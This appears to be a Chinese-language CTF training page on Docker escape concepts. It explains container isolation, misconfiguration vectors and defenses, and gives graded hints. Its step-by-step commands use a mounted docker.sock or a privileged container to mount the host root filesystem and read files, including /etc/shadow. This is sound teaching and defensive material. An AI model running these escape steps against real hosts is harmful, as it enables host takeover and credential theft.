---
layout: page
title: "M105：Docker 逃逸概念"
---

# M105 Docker 逃逸概念

## 一、為什麼要學這一課

Docker 容器預設應與主機隔離，但錯誤配置（如掛載主機 socket、特權模式、敏感 capabilities）會讓容器內執行者脫離容器，存取主機檔案系統甚至取得 root。CTF Misc 題目常把 flag 放在主機檔案上，題目環境是一個配置不當的容器，目標是理解逃逸路徑與防禦原則。本課僅講概念與實驗環境操作，不鼓勵對未授權目標進行逃逸。

## 二、概念重點

1. 容器隔離原理：namespace（PID、網路、掛載、UTS、IPC、user）與 cgroup 資源限制，預設下容器看不到主處程序與主機檔案。
2. 常見逃逸向量：`/var/run/docker.sock` 掛載、特權模式（`--privileged`）、`SYS_ADMIN` capability、敏感路徑掛載（`/` 到 `/host`）。
3. docker.sock 逃逸：誰能操作 docker.sock 誰就能啟動新容器並掛載主機根目錄，達成逃逸。
4. 特權容器：幾乎沒有 namespace 限制，可直接存取主機設備與檔案系統。
5. 防禦：不掛載 docker.sock、不用特權模式、最小化 capability、使用 Rootless Podman、用戶 namespace 對應。
6. CTF 邊界：只在題目給的容器內實驗，不對外部網路或他人環境進行逃逸。

## 三、實作步驟

### 步驟 1：確認身在容器內

```bash
cat /proc/1/cgroup | head -1
mount | grep overlay
ls -la /.dockerenv
```

偵測到 `overlay` 檔案系統或 `/.dockerenv` 通常表示在容器內。

### 步驟 2：檢查 docker.sock 是否可用

```bash
ls -la /var/run/docker.sock
docker ps
```

若 `docker ps` 能列出容器，表示目前程序可操作 Docker 引擎，具備逃逸條件。

### 步驟 3：經由 docker.sock 掛載主機根目錄

啟動一個新容器，將主機 `/` 掛載到容器內的 `/host`：

```bash
docker run -it -v /:/host alpine sh
```

進入後：

```bash
chroot /host
cat /host/flag
# 或直接
cat /host/etc/shadow
```

### 步驟 4：特權容器直接存取主機

若題目容器以 `--privileged` 啟動，可直接掛載主機磁碟分區：

```bash
lsblk
mount /dev/sda1 /mnt
cat /mnt/flag
```

### 步驟 5：確認逃邊界與清理

只在題目環境操作，實驗完畢刪除建立的容器與掛載點，不留下對主機的改動。

## 四、作業清單

1. 在題目容器內判斷是否為容器環境，並記錄證據（/.dockerenv、cgroup）。
2. 檢查 `/var/run/docker.sock` 是否存在且可操作 `docker ps`。
3. 若可用 docker.sock，啟動掛載主機 `/` 的容器並讀取 `/flag`。
4. 若為特權容器，嘗試掛載主機分區並找出 flag。
5. 撰寫逃逸路徑筆記，說明哪些設定導致逃逸，以及該如何修補。

## 五、分級提示與答案

<details>
<summary>提示 1（溫和：方向指引）</summary>
先確認自己在容器內，再檢查是否能操作 Docker。能碰 docker.sock 或是特權容器，通常就是逃逸突破口。
</details>

<details>
<summary>提示 2（中等：具體指令）</summary>
`ls -la /var/run/docker.sock` 確認 socket。`docker ps` 確認權限。`docker run -it -v /:/host alpine sh` 啟動掛載主機根目錄的容器，進入後 `cat /host/flag`。
</details>

<details>
<summary>提示 3（直接：逃逸步驟）</summary>
1) `docker run -it -v /:/host alpine sh`。2) 容器內 `cat /host/flag` 或 `chroot /host` 後讀檔。特權容器則 `lsblk` 找主機分區，`mount /dev/sda1 /mnt` 後讀 `/mnt/flag`。防禦：不掛載 docker.sock、不用 `--privileged`。
</details>
